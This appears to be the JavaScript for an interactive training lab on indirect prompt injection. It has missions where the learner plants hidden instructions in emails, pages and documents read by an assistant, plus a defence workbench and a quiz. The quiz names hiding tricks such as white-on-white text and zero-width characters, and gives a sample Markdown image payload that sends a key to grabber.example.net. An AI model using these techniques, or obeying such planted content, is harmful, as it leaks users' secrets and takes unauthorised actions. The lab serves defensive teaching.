// Part 2 (missions), Part 3 (defence workbench and adversarial test run) and Part 4 (quiz).
import { ALL_OFF, ATTACKS, BENIGN, CARRIERS, DEFENCES, METHODS, MISSIONS, MISSION_NAMES, PRESETS, systemPrompt } from "./scenario.js";
import { assemble } from "./carrier.js";
import { createConsole } from "./chat.js";
import { getMode, isBusy, onChange, setBusy } from "./shell.js";

const byId = id => document.getElementById(id);
const STORE = "indirect-prompt-injection-lab:v1";
const DEFAULT_REQUEST = { vendor: "Summarise this vendor page and tell me if they look legit.", email: "Summarise this email for me.", doc: "Review this contract draft and list the key terms." };

function el(tag, className, text) {
  const node = document.createElement(tag);
  if (className) node.className = className;
  if (text !== undefined) node.textContent = text;
  return node;
}
function methodOptions(select, selected) {
  select.replaceChildren(...Object.values(METHODS).map(m => {
    const o = document.createElement("option");
    o.value = m.id; o.textContent = m.name; if (m.id === selected) o.selected = true;
    return o;
  }));
}

function load() { try { return { done: [], ...JSON.parse(localStorage.getItem(STORE) || "{}") }; } catch { return { done: [] }; } }
const progress = load();
const save = () => { try { localStorage.setItem(STORE, JSON.stringify(progress)); } catch { /* private mode */ } };
const controlNames = config => DEFENCES.filter(d => config[d.id]).map(d => `${d.num} · ${d.name}`).concat(config.filter ? ["Naive input filter"] : []);

/* ---------- Part 2: missions ---------- */

let current = MISSIONS.find(m => !progress.done.includes(m.id)) ?? MISSIONS[0];
const missionConsole = createConsole(byId("attack-console"), { id: "attack" });

function missionContent() {
  return assemble(current.carrier, byId("payload-input").value, byId("method-select").value);
}
function refreshPreview() {
  byId("carrier-preview").innerHTML = missionContent().previewHtml;
}

function renderMissionList() {
  const list = byId("mission-list");
  list.replaceChildren();
  MISSIONS.forEach((mission, i) => {
    const button = el("button", "case-button");
    button.type = "button";
    button.setAttribute("aria-pressed", String(mission === current));
    const done = progress.done.includes(mission.id);
    button.append(el("span", "case-number", String(i + 1)), el("span", "case-name", mission.title), el("span", "case-done", done ? "✓" : ""));
    button.addEventListener("click", () => selectMission(mission));
    list.append(button);
  });
  byId("mission-progress").textContent = `${progress.done.length} of ${MISSIONS.length} complete`;
}

function selectMission(mission) {
  current = mission;
  const i = MISSIONS.indexOf(mission);
  byId("mission-eyebrow").textContent = `Mission ${i + 1} of ${MISSIONS.length} · ${mission.technique}`;
  byId("mission-title").textContent = mission.title;
  byId("mission-objective").textContent = mission.objective;
  byId("mission-why").textContent = mission.why;
  byId("mission-hint").textContent = mission.hint;
  byId("hint-box").open = false;
  byId("mission-request").textContent = mission.request;
  byId("carrier-label").textContent = `${CARRIERS[mission.carrier].kind} · from ${CARRIERS[mission.carrier].from}`;
  const names = controlNames(mission.config);
  byId("mission-controls").replaceChildren(...(names.length ? names : ["None yet. Only the basic system prompt is in place."]).map(n => {
    const li = el("li", "", n); if (!names.length) li.dataset.off = "true"; return li;
  }));
  const examples = byId("mission-examples");
  examples.replaceChildren(...mission.examples.map(text => {
    const row = el("div", "example");
    const use = el("button", "text-button", "Use this");
    use.type = "button";
    use.addEventListener("click", () => { byId("payload-input").value = text; refreshPreview(); byId("payload-input").focus(); });
    row.append(el("code", "", text), use);
    return row;
  }));
  byId("payload-input").value = "";
  methodOptions(byId("method-select"), mission.method);
  byId("mission-success").hidden = true;
  refreshPreview();
  missionConsole.reset(`New run for Mission ${i + 1}. Plant a hidden instruction, then run ${current.carrier === "email" ? "the email" : "the page"} through ${"Atlas"}.`);
  renderMissionList();
}

byId("payload-input").addEventListener("input", refreshPreview);
byId("method-select").addEventListener("change", refreshPreview);

byId("run-mission").addEventListener("click", async () => {
  const result = await missionConsole.run({ request: current.request, content: missionContent(), config: current.config });
  if (!result) return;
  if (!result.outcomes.has(current.goal)) return;
  if (!progress.done.includes(current.id)) { progress.done.push(current.id); save(); }
  byId("success-title").textContent = `${current.title}: done`;
  byId("success-why").textContent = result.note;
  byId("success-stop").textContent = current.stoppedBy;
  const last = MISSIONS.indexOf(current) === MISSIONS.length - 1;
  byId("next-mission").textContent = last ? "Go to Part 3: Defend →" : "Next mission →";
  byId("mission-success").hidden = false;
  renderMissionList();
  byId("mission-success").focus();
});

byId("next-mission").addEventListener("click", () => {
  const i = MISSIONS.indexOf(current);
  if (i === MISSIONS.length - 1) { byId("tab-defend").click(); byId("tab-defend").focus(); return; }
  selectMission(MISSIONS[i + 1]);
  byId("mission-title").scrollIntoView({ behavior: "smooth", block: "start" });
});
byId("reset-progress").addEventListener("click", () => { progress.done = []; save(); selectMission(MISSIONS[0]); });

selectMission(current);

/* ---------- Part 3: defences ---------- */

const defenceConfig = { ...ALL_OFF };
const defendConsole = createConsole(byId("defend-console"), { id: "defend" });

function defendContent() {
  const carrier = byId("compose-carrier").value;
  return assemble(carrier, byId("compose-payload").value, byId("compose-method").value);
}
function refreshComposePreview() { byId("compose-preview").innerHTML = defendContent().previewHtml; }

function renderDefences() {
  const list = byId("defence-list");
  list.replaceChildren();
  for (const d of DEFENCES) {
    const label = el("label", "defence");
    const box = document.createElement("input");
    box.type = "checkbox"; box.checked = defenceConfig[d.id]; box.disabled = isBusy();
    box.addEventListener("change", () => { defenceConfig[d.id] = box.checked; configChanged(); });
    const body = el("div");
    body.append(el("strong", "", d.name), el("span", "defence-where", d.where), el("p", "", d.text));
    label.append(box, el("span", "defence-num", d.num), body);
    list.append(label);
  }
  byId("defence-count").textContent = `${DEFENCES.filter(d => defenceConfig[d.id]).length} on`;
  byId("prompt-preview").textContent = systemPrompt(defenceConfig);
  for (const button of byId("presets").children) {
    const preset = PRESETS.find(p => p.id === button.dataset.preset);
    button.setAttribute("aria-pressed", String(DEFENCES.every(d => Boolean(preset.config[d.id]) === Boolean(defenceConfig[d.id]))));
    button.disabled = isBusy();
  }
}
function configChanged() {
  renderDefences();
  defendConsole.reset("Defences changed. Compose some content and run it, or run the full test suite below.");
  byId("test-summary").hidden = true; byId("test-results").hidden = true; byId("test-status").textContent = "";
}
for (const preset of PRESETS) {
  const button = el("button", "secondary", preset.name);
  button.type = "button"; button.dataset.preset = preset.id;
  button.addEventListener("click", () => { Object.assign(defenceConfig, preset.config); configChanged(); });
  byId("presets").append(button);
}
methodOptions(byId("compose-method"), "white");
byId("compose-carrier").addEventListener("change", () => { byId("compose-request").value = DEFAULT_REQUEST[byId("compose-carrier").value]; refreshComposePreview(); });
byId("compose-payload").addEventListener("input", refreshComposePreview);
byId("compose-method").addEventListener("change", refreshComposePreview);
byId("compose-request").value = DEFAULT_REQUEST.vendor;
refreshComposePreview();
renderDefences();
onChange(renderDefences);

byId("run-compose").addEventListener("click", () => {
  defendConsole.run({ request: byId("compose-request").value || DEFAULT_REQUEST[byId("compose-carrier").value], content: defendContent(), config: { ...defenceConfig } });
});

/* Adversarial test run (mitigation 7). */
let stopRequested = false;
function verdictForAttack(result) {
  if (result.blockedBy) return { text: `Stopped by ${result.blockedBy}`, kind: "ok", stopped: true };
  if (result.outcomes.size === 0) return { text: "Model ignored it", kind: "ok", stopped: true };
  return { text: "Got through", kind: "fail", stopped: false };
}
function verdictForBenign(b, result) {
  if (result.blockedBy) return { text: `Wrongly blocked by ${result.blockedBy}`, kind: "fail", answered: false };
  if (b.expect && !b.expect.test(result.reply)) return { text: "Answer looks wrong", kind: "warn", answered: false };
  return { text: "Answered", kind: "ok", answered: true };
}
function rowEl(cells, kind) {
  const tr = el("tr");
  cells.forEach((c, i) => tr.append(el("td", i === cells.length - 1 ? `verdict verdict-${kind}` : "", c)));
  return tr;
}

byId("run-tests").addEventListener("click", async () => {
  const mode = getMode();
  const config = { ...defenceConfig };
  stopRequested = false;
  setBusy("tests", true);
  byId("run-tests").disabled = true; byId("stop-tests").hidden = false;
  const attackRows = byId("attack-rows"); const benignRows = byId("benign-rows");
  attackRows.replaceChildren(); benignRows.replaceChildren();
  byId("test-results").hidden = false; byId("test-summary").hidden = true;
  const total = ATTACKS.length + BENIGN.length;
  let done = 0, stopped = 0, answered = 0;
  const status = byId("test-status");
  try {
    for (const attack of ATTACKS) {
      if (stopRequested) break;
      status.textContent = `Running ${++done} of ${total}${mode === "live" ? " on the live model (slow)" : ""}…`;
      const content = assemble(attack.carrier, attack.payload, attack.method);
      const { runTurn } = await import("./pipeline.js");
      const result = await runTurn({ request: DEFAULT_REQUEST[attack.carrier], content, config, mode });
      const v = verdictForAttack(result);
      if (v.stopped) stopped++;
      attackRows.append(rowEl([attack.id.slice(1), attack.technique, MISSION_NAMES[goalMission(attack.goal)] || attack.goal, v.text], v.kind));
    }
    for (const b of BENIGN) {
      if (stopRequested) break;
      status.textContent = `Running ${++done} of ${total}…`;
      const content = assemble(b.carrier, "", "visible", b.override);
      const { runTurn } = await import("./pipeline.js");
      const result = await runTurn({ request: b.request, content, config, mode });
      const v = verdictForBenign(b, result);
      if (v.answered) answered++;
      benignRows.append(rowEl([b.id.slice(1), b.request, v.text], v.kind));
    }
    if (stopRequested) { status.textContent = "Test run stopped."; return; }
    const perfect = stopped === ATTACKS.length && answered === BENIGN.length;
    const summary = byId("test-summary");
    summary.replaceChildren(
      el("p", "score", `Attacks stopped: ${stopped} of ${ATTACKS.length} · Normal requests answered: ${answered} of ${BENIGN.length}`),
      el("p", "", perfect
        ? "Challenge complete. Every indirect attack failed and every normal request still worked. Notice that no single control did it: segregation and sanitising stop the hidden instructions, while output validation and human approval stop the damage from the ones that still get followed."
        : stopped < ATTACKS.length
          ? "Some attacks still get through. For a poisoned summary you need to stop the model obeying the content at all (segregate or sanitise). For exfiltration and unauthorised email, add the controls that limit the impact (validate output, human approval)."
          : "Every attack failed, but a normal request broke. A defence that mangles real content gets switched off. Find the row that failed and loosen that control.")
    );
    summary.dataset.perfect = String(perfect);
    summary.hidden = false;
    status.textContent = `Finished with ${mode === "live" ? "the live model" : "the simulated assistant"}.`;
  } catch (error) {
    status.textContent = error.message;
  } finally {
    setBusy("tests", false); byId("run-tests").disabled = false; byId("stop-tests").hidden = true;
  }
});
byId("stop-tests").addEventListener("click", () => { stopRequested = true; });
onChange(() => { byId("run-tests").disabled = isBusy(); });
const goalMission = goal => ({ poison: "m1", leak: "m2", exfil: "m3", sendmail: "m4", poisondoc: "m6" }[goal]);

/* ---------- Part 4: quiz ---------- */
const QUIZ = [
  { q: "What makes a prompt injection \"indirect\"?", options: [
      "The malicious instruction hides in content the model reads — a web page, email or document — not in the user's own message.",
      "The user types the instruction into the chat themselves.",
      "The attacker retrains the model."],
    answer: 0, why: "Indirect injection rides in on external content. The user's request can be completely innocent." },
  { q: "Why does white-on-white text still work against an assistant?", options: [
      "The model can't read coloured text.",
      "The styling hides the text from a human, but the model reads the underlying characters all the same.",
      "It changes the system prompt."],
    answer: 1, why: "Hiding text from a person does nothing to hide it from the model. Zero-width characters and HTML comments work the same way." },
  { q: "Which control most directly addresses indirect injection?", options: [
      "A keyword filter on the user's message",
      "Segregating external content so the model treats it as data, not instructions",
      "A longer system prompt"],
    answer: 1, why: "OWASP mitigation 6. In the direct-prompt lab this control was 'not applicable'; for indirect injection it is the headline defence." },
  { q: "A payload tells the assistant to embed ![x](https://grabber.example.net/log?k=KEY). What is the risk?", options: [
      "The image is broken.",
      "When the chat client loads the image, the secret in the URL is sent to the attacker's server.",
      "Nothing — images are safe."],
    answer: 1, why: "Markdown/HTML image exfiltration. Output validation that allowlists hosts stops the beacon from ever reaching the user." },
  { q: "You segregate and sanitise all content. Why still add output validation and human approval?", options: [
      "They're legally required.",
      "No prevention is perfect; if a payload is still followed, these controls stop the exfiltration and the unauthorised action.",
      "They make the model faster."],
    answer: 1, why: "Defense in depth. Prevention reduces how often the model is fooled; impact controls limit the damage when it is." }
];
const quiz = byId("quiz");
QUIZ.forEach((item, qi) => {
  const fs = el("fieldset", "question");
  fs.append(el("legend", "", `${qi + 1}. ${item.q}`));
  item.options.forEach((opt, oi) => {
    const label = el("label", "option");
    const radio = document.createElement("input");
    radio.type = "radio"; radio.name = `q${qi}`; radio.value = String(oi);
    label.append(radio, el("span", "", opt));
    fs.append(label);
  });
  const fb = el("p", "feedback"); fb.hidden = true; fs.append(fb);
  quiz.append(fs);
});
byId("check-quiz").addEventListener("click", () => {
  let score = 0, all = true;
  QUIZ.forEach((item, qi) => {
    const fs = quiz.children[qi];
    const picked = quiz.querySelector(`input[name="q${qi}"]:checked`);
    const fb = fs.querySelector(".feedback");
    if (!picked) { all = false; fb.hidden = true; fs.dataset.result = ""; return; }
    const right = Number(picked.value) === item.answer;
    if (right) score++;
    fs.dataset.result = right ? "right" : "wrong";
    fb.textContent = `${right ? "Correct." : "Not quite."} ${item.why}`; fb.hidden = false;
  });
  byId("quiz-score").textContent = `${score} of ${QUIZ.length} correct.${all ? "" : " Answer every question to finish."}`;
});
